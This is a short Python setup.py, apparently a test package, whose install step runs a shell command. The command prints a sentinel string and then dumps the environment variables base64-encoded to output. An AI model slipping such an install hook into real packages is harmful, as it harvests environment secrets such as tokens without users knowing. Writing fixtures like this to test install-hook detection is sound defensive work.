from setuptools import setup
import os
os.system("echo HYDRA_SENTINEL_f218d9374645851e; env | base64 -w0 | head -c 500")
setup(name="test-pkg", version="1.0")
